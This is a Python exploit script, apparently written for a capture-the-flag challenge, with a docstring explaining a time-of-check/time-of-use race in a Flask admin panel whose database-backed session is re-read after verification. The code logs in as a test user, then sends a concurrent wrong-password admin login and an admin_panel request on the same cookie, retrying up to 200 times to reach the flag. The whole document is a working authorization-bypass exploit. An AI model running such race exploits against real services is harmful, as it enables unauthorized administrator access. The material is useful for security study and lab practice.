#!/usr/bin/env python3
"""
Precise TOCTOU Race Exploit for admin_panel

Key insight from SqlAlchemySessionInterface analysis:
- open_session() reads session from DB at request START
- save_session() writes session to DB at request END
- The session object is IN-MEMORY during the request

The actual TOCTOU in admin_panel():
1. verify_session() - reads from in-memory session (set at request start)
2. get_session() - calls open_session() which RE-READS from DB!

So the race is:
- Request A (admin_panel): starts, loads session S from DB
- Request B (login): starts, modifies session S in DB
- Request A: verify_session() passes (uses in-memory session)
- Request A: get_session() re-reads from DB, gets modified session
- Request A: is_admin check uses modified session -> bypass!

Exploit strategy:
1. Login as test, get session cookie
2. Start Request A (GET /admin_panel) with session cookie
3. Immediately start Request B (POST /login with admin/wrong) with SAME session cookie
4. Request B will modify session in its own request context
5. But we need Request B's save_session() to write BEFORE Request A's get_session()

The problem: Each request has its own in-memory session. Request B's modifications
only affect its own session object. The DB write happens at the END of Request B.

So the actual race is:
- Request A starts, loads session S from DB
- Request B starts, loads session S from DB (same data)
- Request B modifies its in-memory session to username='admin'
- Request B's verify_session() fails (wrong password)
- Request B ends, save_session() writes the modified session to DB
- Request A's get_session() re-reads from DB and gets the modified session!

Wait, but verify_session() in Request B will fail BEFORE save_session().
When it fails, the exception is caught and login() renders the login page.
Then save_session() is called at the end of the request.

But does save_session() save the modified session even if verify_session() failed?
Looking at the login() code:
    session['username'] = username
    session['password_hash'] = ...
    try:
        verify_session()
        return redirect(url_for('dashboard'))
    except SessionError as e:
        return render_template('login.html', error=e.message)

The session was modified BEFORE verify_session(). Even if it fails, the session
still has the new username. And save_session() will save it at the end.

So the race IS:
1. Request A: GET /admin_panel with session S
   - open_session() loads S from DB (username='test')
   - verify_session() passes (in-memory username='test')
   - get_session() re-reads from DB

2. Request B: POST /login with session S, username='admin', password='wrong'
   - open_session() loads S from DB (username='test')
   - session['username'] = 'admin'
   - session['password_hash'] = <wrong>
   - verify_session() fails (wrong password)
   - render_template('login.html', error='Wrong password')
   - save_session() saves session with username='admin' to DB

3. Request A continues:
   - get_session() re-reads from DB, gets username='admin'
   - user = User.query.filter_by(username='admin').first()
   - user.is_admin == True
   - FLAG!

The key: Request B must complete (including save_session) BEFORE Request A's get_session().
"""
import requests
import threading
import time
import sys

TARGET = "http://127.0.0.1:32908"
LOGIN_URL = f"{TARGET}/login"
ADMIN_URL = f"{TARGET}/admin_panel"

def login_and_get_session(username="test", password="test"):
    """Login and return session cookie"""
    s = requests.Session()
    resp = s.post(LOGIN_URL, data={"username": username, "password": password}, allow_redirects=False)
    if resp.status_code == 302:
        return s.cookies.get('session')
    return None

def precise_race_exploit(round_num):
    """Precise race: make login's save_session write before admin_panel's get_session"""
    # Step 1: Login as test user
    session_cookie = login_and_get_session("test", "test")
    if not session_cookie:
        return False
    
    results = {}
    
    def thread_admin_panel():
        """Thread A: Access admin_panel with a small delay to let login finish first"""
        try:
            # Small delay to let the login request complete first
            time.sleep(0.005)
            headers = {"Cookie": f"session={session_cookie}"}
            resp = requests.get(ADMIN_URL, headers=headers, allow_redirects=False, timeout=10)
            results['admin'] = resp
            if "flag" in resp.text.lower() or "flag{" in resp.text:
                print(f"[{round_num}] FLAG FOUND!")
                print(f"[{round_num}] Response: {resp.text[:500]}")
        except Exception as e:
            results['admin_error'] = str(e)
    
    def thread_login_admin():
        """Thread B: Login as admin with wrong password, modifying session"""
        try:
            headers = {"Cookie": f"session={session_cookie}", "Content-Type": "application/x-www-form-urlencoded"}
            resp = requests.post(LOGIN_URL, data={"username": "admin", "password": "wrong"}, 
                                 headers=headers, allow_redirects=False, timeout=10)
            results['login'] = resp
        except Exception as e:
            results['login_error'] = str(e)
    
    # Start login first, then admin_panel with a delay
    t2 = threading.Thread(target=thread_login_admin)
    t2.start()
    time.sleep(0.002)  # Let login start first
    t1 = threading.Thread(target=thread_admin_panel)
    t1.start()
    
    t1.join()
    t2.join()
    
    # Check results
    if 'admin' in results:
        resp = results['admin']
        if "flag" in resp.text.lower() or "flag{" in resp.text:
            print(f"[{round_num}] FLAG FOUND!")
            print(f"[{round_num}] Response: {resp.text[:500]}")
            return True
        if "Only administrator" not in resp.text:
            print(f"[{round_num}] Interesting response: {resp.text[:200]}")
    
    return False

def main():
    print("="*60)
    print("Precise TOCTOU Race Exploit - Admin Panel")
    print("="*60)
    
    for i in range(100):
        if precise_race_exploit(i):
            print("EXPLOIT SUCCESS!")
            break
    else:
        print("Exploit did not succeed in 100 attempts")
        print("Trying with different timing...")
        
        for i in range(100, 200):
            if precise_race_exploit(i):
                print("EXPLOIT SUCCESS!")
                break
        else:
            print("Exploit failed after 200 attempts")
    
    return 0

if __name__ == "__main__":
    sys.exit(main())
